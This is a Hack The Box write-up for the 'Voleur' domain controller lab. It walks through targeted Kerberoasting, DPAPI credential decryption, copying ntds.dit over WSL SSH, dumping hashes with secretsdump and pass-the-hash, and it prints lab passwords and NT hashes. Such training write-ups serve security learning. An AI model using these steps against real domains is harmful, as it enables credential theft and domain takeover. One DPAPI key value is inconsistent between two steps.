# Voleur — Hack The Box Writeup

| Property       | Value                                                                                                                    |
| -------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | Voleur                                                                                                                   |
| **OS**         | Windows Server (Domain Controller) + WSL (Ubuntu 20.04)                                                                  |
| **IP**         | 10.129.232.130                                                                                                           |
| **Domain**     | voleur.htb                                                                                                               |
| **Difficulty** | Medium                                                                                                                   |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                               |
| **Tags**       | Active Directory, Kerberos-only Auth, NTLM Disabled, BloodHound, Targeted Kerberoasting, ForceChangePassword, Account Restore, DPAPI, SMB File Read, WSL, NTDS.dit, secretsdump |

---

## Summary

Voleur is a Medium-difficulty Windows Domain Controller where the whole game is played over **Kerberos** — NTLM authentication is disabled, so every single tool we run has to talk Kerberos rather than fall back to NTLM. We start with a set of given credentials (`ryan.naylor`) . `ryan.naylor` can read the `IT` share, which holds a password-protected `Access_Review.xlsx`. Cracking it with `office2john` + `john` hands us a goldmine: a table of users, roles, and — crucially — cleartext passwords for several service accounts (`svc_ldap`, `svc_iis`) and the reset password of a deleted user (`todd.wolfe`).

With `svc_ldap` we run BloodHound and the picture becomes clear: `svc_ldap` has `WriteSPN` over `svc_winrm` and  GenericWrite over `lacey.miller`, is a member of `restore_users` (so we can restore the deleted `todd.wolfe`), and has `GenericWrite` over the `Second-Line Support Technicians` OU. There are no pre-existing AS-REP/kerberoastable objects, so we create our own: **targeted Kerberoasting** against `svc_winrm` and `lecey.miller` (ADCS isn't used so shadow credentials attack is not soable). The `$krb5tgs$23` hash cracks in Hashcat (`AFireInsidedeOzarctica980219afi`), and `svc_winrm` has WinRM access — we grab the user flag.

`lacey.miller`'s hash won't crack and her password change fights us, so we pivot to restoring `todd.wolfe` (we have `restore` rights via `restore_users`). He comes back in `Second-Line Support Technicians`, but his account is disabled — we strip the `ACCOUNTDISABLE` UAC flag with `bloodyAD`. WinRM as `todd.wolfe` keeps failing, but his profile on the share is a full disk dump, so we pull his **DPAPI master key + credential blobs** with `impacket-smbclient` and decrypt them locally using his password. Out falls `jeremy.combs : qT3V9pLXyN7W4m`.

`jeremy.combs` (Third-Line Support) has WinRM. In `C:\IT\Third-Line Support` we find `id_rsa` and a `Note.txt` from the admin about WSL and backups. The `Backups` folder itself is ACL-locked, but the SSH key lets us log into the **WSL instance** on port 2222 as `svc_backup` — a Linux box that can see the Windows filesystem under `/mnt/c/`. From there we simply read the backup: `ntds.dit`, `SYSTEM`, `SECURITY`. `secretsdump` on the trio dumps the whole domain, including the `Administrator` NT hash. Pass-the-Hash → WinRM → root flag.


A lot of play and debugging with tools...

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.232.130
```

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2222/tcp  open  ssh           OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
54317/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
54318/tcp open  msrpc         Microsoft Windows RPC
54345/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OSs: Windows, Linux; CPE: cpe:/o:microsoft:windows, cpe:/o:linux:linux_kernel
```

| Port    | State | Service         | Version / Notes                                             |
|:--------|:------|:----------------|:------------------------------------------------------------|
| 53/tcp  | open  | DNS             | Simple DNS Plus                                             |
| 88/tcp  | open  | Kerberos        | Microsoft Windows Kerberos                                  |
| 389/tcp | open  | LDAP            | AD LDAP, domain `voleur.htb`                                |
| 445/tcp | open  | SMB             | signing enabled + required                                  |
| 2222/tcp| open  | SSH             | OpenSSH 8.2p1 **Ubuntu** (WSL — Linux + Windows on one host) |
| 5985/tcp| open  | WinRM           | Microsoft HTTPAPI httpd 2.0                                 |

> **Theory — Port Combination Analysis:**
> This is a textbook **Domain Controller** footprint: `53/88/389/445/464/3268/5985/9389`. The one that stands out immediately is `2222/tcp` running an **Ubuntu** OpenSSH server — on a Windows DC that screams **WSL** (Windows Subsystem for Linux). Keep that in your head: at some point there's a Linux footpath hiding behind this Windows box. The `5985` (WinRM) is our eventual interactive shell. Nothing web-facing here — the whole engagement is Active Directory.

### 1.2 Initial Credentials & Kerberos-only Reality

We're handed credentials right at the start:

```
ryan.naylor / HollowOct31Nyt
```

Let's validate them over SMB:

```bash
nxc smb 10.129.232.130 -u 'ryan.naylor' -p 'HollowOct31Nyt'
```

```
SMB         10.129.232.130  445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB         10.129.232.130  445    DC               [-] voleur.htb\ryan.naylor:HollowOct31Nyt STATUS_NOT_SUPPORTED
```

> **Theory — `NTLM:False` and `STATUS_NOT_SUPPORTED`:**
> The credentials are likely fine — the problem is the *authentication method*. `NetExec` reports `NTLM:False`, and the login fails with `STATUS_NOT_SUPPORTED` rather than `STATUS_LOGON_FAILURE`. That's the tell: **NTLM authentication is disabled on this domain**, so a plain user+password SMB login can't work. Everything from here on has to go through **Kerberos** — which means getting a TGT first and exporting it into a ccache.

Before wrangling tickets, let me get the DNS picture so name resolution doesn't bite me later:

```bash
dig axfr @10.129.232.130 voleur.htb
```

```
;; Connection to 10.129.232.130#53(10.129.232.130) for voleur.htb failed: timed out.
;; no servers could be reached
```

No zone transfer. Fine — let me just query the domain records:

```bash
dig any @10.129.232.130 voleur.htb
```

```
;; ANSWER SECTION:
voleur.htb.		600	IN	A	10.129.232.53
voleur.htb.		600	IN	A	10.10.11.76
voleur.htb.		600	IN	A	10.129.232.130
voleur.htb.		3600	IN	NS	dc.voleur.htb.
voleur.htb.		3600	IN	SOA	dc.voleur.htb. hostmaster.voleur.htb. 163 900 600 86400 3600

;; ADDITIONAL SECTION:
dc.voleur.htb.		3600	IN	A	10.129.232.130
```

So the DC is `dc.voleur.htb` → `10.129.232.130`. (The other two A records are stale/old IPs — only `.130` answers a ping, as expected.)

Add it to `/etc/hosts`:

```bash
echo "10.129.232.130 dc.voleur.htb voleur.htb" | sudo tee -a /etc/hosts
```

### 1.3 Getting a TGT and Validating Kerberos Access

Since NTLM is dead, let's request a Kerberos TGT for `ryan.naylor`:

```bash
impacket-getTGT 'voleur.htb/ryan.naylor:HollowOct31Nyt' -dc-ip 10.129.232.130
```

```
[*] Saving ticket in ryan.naylor.ccache
```

```bash
export KRB5CCNAME=$(pwd)/ryan.naylor.ccache
```

```bash
klist
```

```
Ticket cache: FILE:/home/kalipiotr/Desktop/HTB/machines/voleur/ryan.naylor.ccache
Default principal: ryan.naylor@VOLEUR.HTB

Valid starting       Expires              Service principal
12/08/2026 18:00:47  12/09/2026 04:00:47  krbtgt/VOLEUR.HTB@VOLEUR.HTB
	renew until 12/09/2026 18:00:46
```

Now use the cache instead of a password:

```bash
nxc smb dc.voleur.htb --use-kcache --shares
```

```
SMB         dc.voleur.htb   445    dc               [*]  x64 (name:dc) (domain:voleur.htb) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB         dc.voleur.htb   445    dc               [+] VOLEUR.HTB\ryan.naylor from ccache
SMB         dc.voleur.htb   445    dc               [*] Enumerated shares
SMB         dc.voleur.htb   445    dc               Share           Permissions            Remark
SMB         dc.voleur.htb   445    dc               -----           -----------            ------
SMB         dc.voleur.htb   445    dc               ADMIN$                                 Remote Admin
SMB         dc.voleur.htb   445    dc               C$                                     Default share
SMB         dc.voleur.htb   445    dc               Finance
SMB         dc.voleur.htb   445    dc               HR
SMB         dc.voleur.htb   445    dc               IPC$            READ                   Remote IPC
SMB         dc.voleur.htb   445    dc               IT              READ
SMB         dc.voleur.htb   445    dc               NETLOGON        READ                   Logon server share
SMB         dc.voleur.htb   445    dc               SYSVOL          READ                   Logon server share
```

Kerberos works and `ryan.naylor` has `READ` on the **`IT`** share. That's our first real lead.

---

## 2. Initial Access — The `IT` Share and `Access_Review.xlsx`

### 2.1 Downloading the `IT` Share

```bash
nxc smb dc.voleur.htb --use-kcache -M spider_plus -o DOWNLOAD_FLAG=true SHARE=IT
```

Inside the share there's a single interesting file: `IT/First-Line Support/Access_Review.xlsx`, password-protected.

### 2.2 Cracking the Excel Password

Office documents are encrypted with a hash we can attack offline. `office2john` extracts it:

```bash
office2john 'IT/First-Line Support/Access_Review.xlsx' > access_review.hash
```

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt access_review.hash
```

```
Loaded 1 password hash (Office, 2007/2010/2013 [SHA1 256/256 AVX2 8x / SHA512 256/256 AVX2 4x AES])
Cost 1 (MS Office version) is 2013 for all loaded hashes
Cost 2 (iteration count) is 100000 for all loaded hashes
football1        (Access_Review.xlsx)
1g 0:00:00:01 DONE (2026-12-08 18:21) 0.6897g/s 540.7p/s 540.7c/s 540.7C/s batista..lolita
```

Password is `football1` — a weak, human password, cracked in a second. Open it up and it's an **access review spreadsheet**, i.e. a gift-wrapped map of the domain:

| **User**             | **Job Title**                  | **Permissions**          | **Notes**                                                             |
| -------------------- | ------------------------------ | ------------------------ | --------------------------------------------------------------------- |
| Ryan.Naylor          | First-Line Support Technician  | SMB                      | Has Kerberos Pre-Auth disabled temporarily to test legacy systems.    |
| Marie.Bryant         | First-Line Support Technician  | SMB                      |                                                                       |
| Lacey.Miller         | Second-Line Support Technician | Remote Management Users  |                                                                       |
| ~~Todd.Wolfe~~       | Second-Line Support Technician | Remote Management Users  | Leaver. Password was reset to NightT1meP1dg3on14 and account deleted. |
| Jeremy.Combs         | Third-Line Support Technician  | Remote Management Users. | Has access to Software folder.                                        |
| Administrator        | Administrator                  | Domain Admin             | Not to be used for daily tasks!                                       |
|                      |                                |                          |                                                                       |
| **Service Accounts** |                                |                          |                                                                       |
| svc_backup           |                                | Windows Backup           | Speak to Jeremy!                                                      |
| svc_ldap             |                                | LDAP Services            | P/W - M1XyC9pW7qT5Vn                                                  |
| svc_iis              |                                | IIS Administration       | P/W - N5pXyW1VqM7CZ8                                                  |
| svc_winrm            |                                | Remote Management        | Need to ask Lacey as she reset this recently.                         |

> **Theory — Why an access review file is gold:**
>Someone exported the user access review to a spreadsheet and then "protected" it with a dictionary word. It leaks two service-account cleartext passwords (`svc_ldap`, `svc_iis`), the reset password of a **deleted** user (`todd.wolfe`), and a full role map. The `svc_ldap` password is the immediate win because LDAP service accounts almost always have juicy ACL rights. The `todd.wolfe` entry hints at a "restore a deleted account" path. We'll validate all of this against BloodHound instead of trusting the sheet blindly.

Let me get a TGT for `svc_ldap` right away and start mapping:

```bash
kdestroy
impacket-getTGT 'voleur.htb/svc_ldap:M1XyC9pW7qT5Vn' -dc-ip 10.129.232.130
export KRB5CCNAME=$(pwd)/svc_ldap.ccache
```

Confirm it works:

```bash
nxc smb dc.voleur.htb --use-kcache --shares
```

```
SMB         dc.voleur.htb   445    dc               [+] VOLEUR.HTB\svc_ldap from ccache
SMB         dc.voleur.htb   445    dc               IT              READ
```

### 2.3 BloodHound — Mapping the Domain

With a valid Kerberos session, collect everything and hand it to BloodHound:

```bash
bloodhound-python -u ryan.naylor -d voleur.htb -ns 10.129.232.130 -c all -k -no-pass --zip
bloodhound-start
```

Note the `-k -no-pass` — again because NTLM is off, everything is Kerberos with a ccache.

> **Theory — Reading BloodHound before touching anything:**
> First sanity check: **no AS-REP roastable objects, no kerberoastable objects.** So there's no "free" hash lying around — we're going to *have* to abuse an ACL to manufacture the attack surface. The interesting part is `svc_ldap`'s outbound rights. BloodHound shows it can:
>
> - `WriteSPN` over `svc_winrm` → we can perform  **targeted-Kerberoast**  over `svc_winrm`.
> - `GenericWrite` over `lacey.miller` → targeted-Kerberoast *or* `ForceChangePassword` on Lacey.
> - `GenericWrite` over the `Second-Line Support Technicians` OU → we can add users to that group.
> - Member of `restore_users` → we can **restore the deleted `todd.wolfe`**.

![BloodHound — svc_ldap outbound rights (WriteSPN over svc_winrm / lacey.miller, GenericWrite over the OU, member of restore_users)](images_writeup/bloodhound_svc_ldap_rights.png)

So the plan writes itself: manufacture a Kerberoastable SPN on `svc_winrm` (the account with the known WinRM role), crack it, and get into WinRM. If that fails we have Lacey as a backup (ForceChangePassword) and Todd via restore.

---

## 3. User Access — Targeted Kerberoasting and WinRM

### 3.1 First Try — `lacey.miller` (Targeted Kerberoast)

The most tempting target from BloodHound was `lacey.miller` (she is a member of second-line support group), because we have `GenericWrite` over her — that means two independent shots: roast her, or just reset her password. Let's start with the roast. She has no SPN of her own, so `WriteSPN` lets us manufacture one and pull a `$krb5tgs$23` hash:

```bash
python3 targetedKerberoast.py -d voleur.htb -u svc_ldap -p 'M1XyC9pW7qT5Vn' -k --dc-ip 10.129.232.130 --dc-host dc.voleur.htb --request-user lacey.miller
```

```
[*] Starting kerberoast attacks
[*] Attacking user (lacey.miller)
[VERBOSE] SPN added successfully for (lacey.miller)
[+] Printing hash for (lacey.miller)
$krb5tgs$23$*lacey.miller$VOLEUR.HTB$voleur.htb/lacey.miller*$dd08a039ccf8dbd83e8f978a103b7a82$981ef438d12fd818... (truncated)
[VERBOSE] SPN removed successfully for (lacey.miller)
```

Crack it:

```bash
hashcat -m 13100 lacey.miller.kerb /usr/share/wordlists/rockyou.txt
```

> **Dead End 1 — Lacey's hash never cracked.** Nothing in rockyou. The notes also confirm this domain has **no ADCS**, so Shadow Credentials (the usual "skip the cracking" fallback) is off the table too.

Since the roast failed, the backup plan was the other right we hold: `GenericWrite` → **`ForceChangePassword`** on Lacey. I tried to reset her password with `bloodyAD`, but:

> **Dead End 2 — the password change wouldn't go through either.** So Lacey goes on the "come back later" pile. We still have `svc_winrm` (also `WriteSPN`-able) and the `restore_users` route via the `todd.wolfe` entry in the spreadsheet — let's chase those.

### 3.2 Targeted Kerberoast against `svc_winrm`

> **Theory — Targeted Kerberoasting:**
> Classic Kerberoasting only works on accounts that *already* have an SPN. `WriteSPN` lets us add one to an arbitrary account. Once `svc_winrm` has an SPN, any authenticated user can request a service ticket for it, and that ticket is encrypted with `svc_winrm`'s password-derived key — i.e. a crackable `$krb5tgs$23` hash. The `targetedKerberoast.py` tool does the add-SPN → request → remove-SPN dance automatically.

I had trouble getting the ccache picked up by this tool, so I just fed it the password directly:

```bash
python3 targetedKerberoast.py -d voleur.htb -u svc_ldap -p 'M1XyC9pW7qT5Vn' -k --dc-ip 10.129.232.130 --dc-host dc.voleur.htb  --request-user svc_winrm
```

```
[*] Starting kerberoast attacks
[*] Attacking user (svc_winrm)
[VERBOSE] SPN added successfully for (svc_winrm)
[+] Printing hash for (svc_winrm)
$krb5tgs$23$*svc_winrm$VOLEUR.HTB$voleur.htb/svc_winrm*$c8c5a2c8e1b9d22e835ee8a1c6469e66$10923000f8330a17... (truncated)
[VERBOSE] SPN removed successfully for (svc_winrm)
```

Crack it (mode `13100` = Kerberos 5 TGS-REP etype 23):

```bash
hashcat -m 13100 svc_winrm.kerb /usr/share/wordlists/rockyou.txt
```

```
AFireInsidedeOzarctica980219afi
```

**Recovered credential:** `svc_winrm : AFireInsidedeOzarctica980219afi`

### 3.3 Getting into WinRM

`svc_winrm` is the Remote Management service account, so WinRM should be the door. Get its TGT:

```bash
kdestroy
impacket-getTGT 'voleur.htb/svc_winrm:AFireInsidedeOzarctica980219afi' -dc-ip 10.129.232.130
export KRB5CCNAME=$(pwd)/svc_winrm.ccache
```

Configure `/etc/krb5.conf` so Kerberos-aware tools (Evil-WinRM) can find the KDC:

```ini
[libdefaults]
    default_realm = VOLEUR.HTB
    dns_lookup_realm = false
    dns_lookup_kdc = false
    rdns = false
    ticket_lifetime = 24h
    forwardable = true
    udp_preference_limit = 1

[realms]
    VOLEUR.HTB = {
        kdc = 10.129.232.130
        admin_server = 10.129.232.130
    }

[domain_realm]
    .voleur.htb = VOLEUR.HTB
    voleur.htb = VOLEUR.HTB
```

```bash
evil-winrm -i dc.voleur.htb -r voleur.htb
```

```
*Evil-WinRM* PS C:\Users\svc_winrm\Desktop> whoami
voleur\svc_winrm
```

### 3.4 User Flag

```powershell
*Evil-WinRM* PS C:\Users\svc_winrm\Desktop> type user.txt
b80025fa58842a524a4eb68bffa0da1d
```

**🚩 User flag obtained.**

---

## 4. Privilege Escalation — Restore Todd, DPAPI, WSL, and NTDS.dit

### 4.1 Restoring the Deleted `todd.wolfe`

We're a member of `restore_users`, `bloodyad` can un-delete the account:

```bash
bloodyad -d voleur.htb -u svc_ldap -k --host dc.voleur.htb --dc-ip 10.129.232.130 set restore 'todd.wolfe'
```

```
[+] todd.wolfe has been restored successfully under CN=Todd Wolfe,OU=Second-Line Support Technicians,DC=voleur,DC=htb
```

Let's re-check his rights in BloodHound now that he's back:

![BloodHound — restored todd.wolfe rights (Second-Line Support Technicians, remote access to DC)](images_writeup/bloodhound_todd_wolfe_rights.png)

He's in `Second-Line Support Technicians` and has remote access to the DC. We already know his password from the spreadsheet (`NightT1meP1dg3on14`).

Get his TGT:

```bash
kdestroy
impacket-getTGT voleur.htb/todd.wolfe:'NightT1meP1dg3on14' -dc-ip 10.129.232.130
export KRB5CCNAME=$(pwd)/todd.wolfe.ccache
```

```bash
nxc smb dc.voleur.htb --use-kcache --shares
```

```
SMB         dc.voleur.htb   445    dc               [+] VOLEUR.HTB\todd.wolfe from ccache
```

### 4.2 Dead End — Todd's WinRM, but His Profile Is a Goldmine

```bash
evil-winrm-py -i dc.voleur.htb --kerberos --no-pass
```

```
[-] SpnegoError (4294967295): Major (851968): Unspecified GSS failure.
    Minor (2529638932): TGT has been revoked
```

> **Dead End 3 — "TGT has been revoked":** the account is still **disabled** (`ACCOUNTDISABLE`), so even though the ticket was issued, it can't be used. Restoring a deleted object does *not* re-enable it. Strip the flag:

```bash
bloodyad -d voleur.htb -u svc_ldap -k --host dc.voleur.htb --dc-ip 10.129.232.130 remove uac todd.wolfe -f ACCOUNTDISABLE
```

```
[+] ['ACCOUNTDISABLE'] property flags removed from todd.wolfe's userAccountControl
```

Fresh ticket:

```bash
rm -f todd.wolfe.ccache
impacket-getTGT voleur.htb/todd.wolfe:'NightT1meP1dg3on14' -dc-ip 10.129.232.130
export KRB5CCNAME=$(pwd)/todd.wolfe.ccache
```

> **Dead End 4 — WinRM as `todd.wolfe` still wouldn't connect** (tried Evil-WinRM and `evil-winrm-py`, and an `svc_winrm`→RunasCs hop — none stuck). But BloodHound says he has a full disk/profile on the server anyway. A user whose profile we can read over SMB is a **DPAPI** target, and that doesn't need WinRM at all.

### 4.3 DPAPI — Pulling Todd's Master Key and Credential Blob

Connect to the share as `todd.wolfe` and grab the DPAPI artifacts straight off his profile:

```bash
impacket-smbclient -k -no-pass todd.wolfe@dc.voleur.htb
```

```
# use IT
# cd "Second-Line Support/Archived Users/todd.wolfe"
```

First the **master key** (`AppData\Roaming\Microsoft\Protect\<SID>`):

```
# cd AppData\Roaming\Microsoft\Protect
# ls
CREDHIST
S-1-5-21-3927696377-1337352550-2781715495-1110
SYNCHIST
# cd S-1-5-21-3927696377-1337352550-2781715495-1110
# ls
08949382-134f-4c63-b93c-ce52efc0aa88
BK-VOLEUR
Preferred
# get 08949382-134f-4c63-b93c-ce52efc0aa88
```

Then the **credential blob** (`AppData\Roaming\Microsoft\Credentials`):

```
# cd AppData\Roaming\Microsoft\Credentials
# ls
772275FAD58525253490A9B0039791D3
# get 772275FAD58525253490A9B0039791D3
```

> **Theory — DPAPI offline decryption:**
> A DPAPI master key is encrypted with a key derived from the user's password (via their NTLM hash). Because we *know* Todd's password (`NightT1meP1dg3on14`), `impacket-dpapi masterkey -password` can decrypt the master key offline. Once we have the plaintext master key, `impacket-dpapi credential -key` decrypts any credential blob that was protected with it. No live user context, no WinRM — pure offline crypto. This is exactly why a disabled-but-restorable user with a saved Windows credential is a whole path on its own.

Decrypt the master key with Todd's password:

```bash
impacket-dpapi masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 \
  -sid S-1-5-21-3927696377-1337352550-2781715495-1110 -password NightT1meP1dg3on14
```

```
Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
```

Now decrypt the credential blob with that key:

```bash
impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3 \
  -key 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e2402b8a9dfb92a0d15969ccae6f550650a83
```

```
[CREDENTIAL]
LastWritten : 2025-01-29 12:55:19+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=Jezzas_Account
Username    : jeremy.combs
Unknown     : qT3V9pLXyN7W4m
```

**Recovered credential:** `jeremy.combs : qT3V9pLXyN7W4m` — the Third-Line Support technician who per the spreadsheet has WinRM and access to the Software folder.

### 4.4 Foothold as `jeremy.combs`

```bash
kdestroy
impacket-getTGT 'voleur.htb/jeremy.combs:qT3V9pLXyN7W4m' -dc-ip 10.129.232.130
export KRB5CCNAME=$(pwd)/jeremy.combs.ccache
```

```bash
evil-winrm -i dc.voleur.htb -r voleur.htb
```

```
*Evil-WinRM* PS C:\Users\jeremy.combs\Documents> whoami
voleur\jeremy.combs
```

In `C:\IT\Third-Line Support`:

```powershell
*Evil-WinRM* PS C:\IT\Third-Line Support> dir

    Directory: C:\IT\Third-Line Support

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         1/30/2025   8:11 AM                Backups
-a----         1/30/2025   8:10 AM           2602 id_rsa
-a----         1/30/2025   8:07 AM            186 Note.txt.txt
```

```powershell
*Evil-WinRM* PS C:\IT\Third-Line Support> type "C:/IT/Third-Line Support/Note.txt.txt"
```

```
Jeremy,

I've had enough of Windows Backup! I've part configured WSL to see if we can utilize any of the backup tools from Linux.

Please see what you can set up.

Thanks,

Admin
```

> **Theory — putting the notes together:** The admin explicitly says they set up **WSL** to use Linux backup tooling. We already flagged port `2222` as Ubuntu OpenSSH in recon. And here's a private SSH key sitting right next to the note. The `Backups` folder itself is **ACL-denied** to Jeremy — but the WSL instance likely has a different (Linux) view of the same filesystem under `/mnt/c/`. So: use the key to SSH into WSL as the backup account and read the backup from the Linux side, bypassing the Windows folder ACL entirely.

### 4.5 SSH into WSL as `svc_backup`

Copy `id_rsa` locally, then log in over port `2222` as `svc_backup` (the backup service account we saw in BloodHound):

```bash
ssh -i id_rsa -p 2222 svc_backup@10.129.232.130
```

```
Welcome to Ubuntu 20.04 LTS (GNU/Linux 4.4.0-20348-Microsoft x86_64)
...
svc_backup@DC:~$ id
uid=1000(svc_backup) gid=1000(svc_backup) groups=1000(svc_backup),4(adm),...,27(sudo),...
```

We're in the WSL container as `svc_backup`. The Windows `Backups` folder now lives under `/mnt/c/IT/Third-Line Support/Backups/`:

```bash
svc_backup@DC:~$ ls /mnt/c/IT/Third-Line\ Support/Backups/
'Active Directory'   registry
```

```bash
svc_backup@DC:~$ ls /mnt/c/IT/Third-Line\ Support/Backups/Active\ Directory/
ntds.dit  ntds.jfm
```

```bash
svc_backup@DC:~$ ls /mnt/c/IT/Third-Line\ Support/Backups/registry/
SECURITY  SYSTEM
```

That's a **complete AD backup**: `ntds.dit` plus the `SYSTEM` and `SECURITY` registry hives. Let me exfil them:

```bash
scp -i id_rsa -P 2222 "svc_backup@10.129.232.130:/mnt/c/IT/Third-Line Support/Backups/registry/SYSTEM" ./SYSTEM
scp -i id_rsa -P 2222 "svc_backup@10.129.232.130:/mnt/c/IT/Third-Line Support/Backups/registry/SECURITY" ./SECURITY
scp -i id_rsa -P 2222 "svc_backup@10.129.232.130:/mnt/c/IT/Third-Line Support/Backups/Active Directory/ntds.dit" ./ntds.dit
```

### 4.6 Dumping the Domain and Taking Over

`secretsdump` in `LOCAL` mode reads the NTDS from the offline files (it pulls the `bootKey` from `SYSTEM`):

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
```

```
[*] Target system bootKey: 0xbbdd1a32433b87bcc9b875321b883d2d
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] PEK # 0 found and decrypted: 898238e1ccd2ac0016a18c53f4569f40
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e656e07c56d831611b577b160b259ad2:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC$:1000:aad3b435b51404eeaad3b435b51404ee:d5db085d469e3181935d311b72634d77:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5aeef2c641148f9173d663be744e323c:::
voleur.htb\ryan.naylor:1103:...:3988a78c5a072b0a84065a809976ef16:::
voleur.htb\lacey.miller:1105:...:2ecfe5b9b7e1aa2df942dc108f749dd3:::
voleur.htb\svc_ldap:1106:...:0493398c124f7af8c1184f9dd80c1307:::
voleur.htb\svc_backup:1107:...:f44fe33f650443235b2798c72027c573:::
voleur.htb\svc_iis:1108:...:246566da92d43a35bdea2b0c18c89410:::
voleur.htb\jeremy.combs:1109:...:7b4c3ae2cbd5d74b7055b7f64c0b3b4c:::
voleur.htb\svc_winrm:1601:...:5d7e37717757433b4780079ee9b1d421:::
[*] Kerberos keys from ntds.dit
...
```

The `Administrator` NT hash is right there: `e656e07c56d831611b577b160b259ad2`. Pass-the-Hash into a TGT:

```bash
kdestroy
impacket-getTGT -hashes :e656e07c56d831611b577b160b259ad2 'voleur/administrator' -dc-ip 10.129.232.130
export KRB5CCNAME=$(pwd)/administrator.ccache
```

```bash
evil-winrm -i dc.voleur.htb -r VOLEUR.HTB
```

```powershell
*Evil-WinRM* PS C:\Users\Administrator\desktop> type root.txt
ae1ba38cd490c5af640266da051d27e8
```

**🚩 Root flag obtained: `ae1ba38cd490c5af640266da051d27e8`**

---

## 5. Attack Path Summary

```
         ┌──────────────────────────────────┐
         │  Nmap — DC footprint + 2222/SSH   │
         │  (Ubuntu/WSL hiding on a Winbox)  │
         │  NTLM disabled → Kerberos only    │
         └───────────────┬──────────────────┘
                         │  given: ryan.naylor:HollowOct31Nyt
                         │  dig any → dc.voleur.htb
                         ▼
         ┌──────────────────────────────────┐
         │  getTGT → ryan.naylor ccache      │
         │  SMB IT share = READ              │
         │  Access_Review.xlsx (football1)   │
         │  ► svc_ldap, svc_iis passwords    │
         │  ► todd.wolfe reset password      │
         └───────────────┬──────────────────┘
                         │  svc_ldap TGT + BloodHound
                         │  no AS-REP / no kerberoast yet
                         ▼
          ┌──────────────────────────────────┐
          │  svc_ldap: WriteSPN/GenericWrite  │
          │                   over many users │
          │  first: lacey.miller               │
          │  → targeted kerberoast             │
          │  hash won't crack, no ADCS,        │
          │  ForceChangePassword fails         │
          │  = DEAD END                        │
          └───────────────┬──────────────────┘
                          │  next: svc_winrm (also WriteSPN)
                          │  targeted kerberoast
                          │  hashcat 13100 → AFire...fi
                          ▼
          ┌──────────────────────────────────┐
          │  svc_winrm TGT → Evil-WinRM       │
          │  ► 🚩 user.txt                    │
          └───────────────┬──────────────────┘
                          │  restore_users → un-delete Todd
                          │  strip ACCOUNTDISABLE (bloodyAD)
                          ▼
          ┌──────────────────────────────────┐
          │  Todd WinRM = DEAD END             │
          │  BUT his profile is on the share  │
          └───────────────┬──────────────────┘
                          │  read profile over SMB
                          ▼
         ┌──────────────────────────────────┐
         │  impacket-smbclient (Todd profile)│
         │  DPAPI masterkey + credential     │
         │  decrypt w/ Todd password         │
         │  ► jeremy.combs:qT3V9pLXyN7W4m    │
         └───────────────┬──────────────────┘
                         │  jeremy.combs WinRM
                         │  C:\IT\Third-Line Support:
                         │  id_rsa + Note.txt (WSL/backup)
                         ▼
         ┌──────────────────────────────────┐
         │  Backups ACL-denied → pivot to WSL│
         │  ssh -i id_rsa -p 2222 svc_backup │
         │  /mnt/c/.../Backups               │
         │  ► ntds.dit + SYSTEM + SECURITY   │
         └───────────────┬──────────────────┘
                         │  secretsdump LOCAL
                         │  Administrator NT hash
                         ▼
         ┌──────────────────────────────────┐
         │  Pass-the-Hash → Administrator    │
         │  ► 🚩 root.txt                    │
         └──────────────────────────────────┘
```

---

## 6. Tools Used

| Tool                         | Purpose                                                                   |
|:-----------------------------|:--------------------------------------------------------------------------|
| **Nmap**                     | Full TCP port scan, service/version detection                             |
| **NetExec (nxc)**            | SMB validation, share enumeration, `spider_plus` download of `IT`         |
| **dig**                      | DNS `ANY` query to resolve `dc.voleur.htb` (AXFR failed)                  |
| **impacket-getTGT / klist**  | Obtaining and managing Kerberos ccache tickets (NTLM disabled)            |
| **office2john + John**       | Extracting and cracking the `Access_Review.xlsx` password                 |
| **bloodhound-python**        | AD data collection (BloodHound) — ACL/privilege mapping                   |
